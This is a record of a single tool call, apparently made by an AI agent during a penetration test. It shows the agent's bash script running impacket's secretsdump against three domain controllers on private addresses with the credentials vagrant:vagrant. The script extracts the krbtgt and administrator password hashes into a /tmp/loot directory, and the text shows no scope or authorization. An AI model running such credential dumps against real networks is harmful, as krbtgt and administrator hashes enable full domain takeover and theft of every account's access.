# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~120s, run secretsdump.py main() via subprocess on 3 DCs with vagrant:vagrant to extract krbtgt+administrator hashes","directly_call_identifier":"secretsdump_3dc_via_main_subprocess","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"set +e\nmkdir -p /tmp/loot/secretsdump\ncd /tmp/loot/secretsdump\n\n# 通过 subprocess 直接调 secretsdump.py 主入口（vagrant:vagrant）\nSECRETSDUMP=/home/djx/.local/lib/python3.8/site-packages/impacket/examples/secretsdump.py\n\nfor entry in \"vagrant:vagrant@192.168.56.10\" \"vagrant:vagrant@192.168.56.11\" \"vagrant:vagrant@192.168.56.12\"; do\n    echo \"==========================================\"\n    echo \"TARGET: $entry\"\n    echo \"==========================================\"\n    python3 \"$SECRETSDUMP\" \"$entry\" -just-dc-user krbtgt -outputfile \"${entry##*@}_krbtgt.log\" 2\u003e\u00261 | tail -40\n    echo \"---\"\n    python3 \"$SECRETSDUMP\" \"$entry\" -just-dc-user administrator -outputfile \"${entry##*@}_admin.log\" 2\u003e\u00261 | tail -20\ndone\n\necho \"=== Output files ===\"\nls -la /tmp/loot/secretsdump/\n","timeout":180}}
```

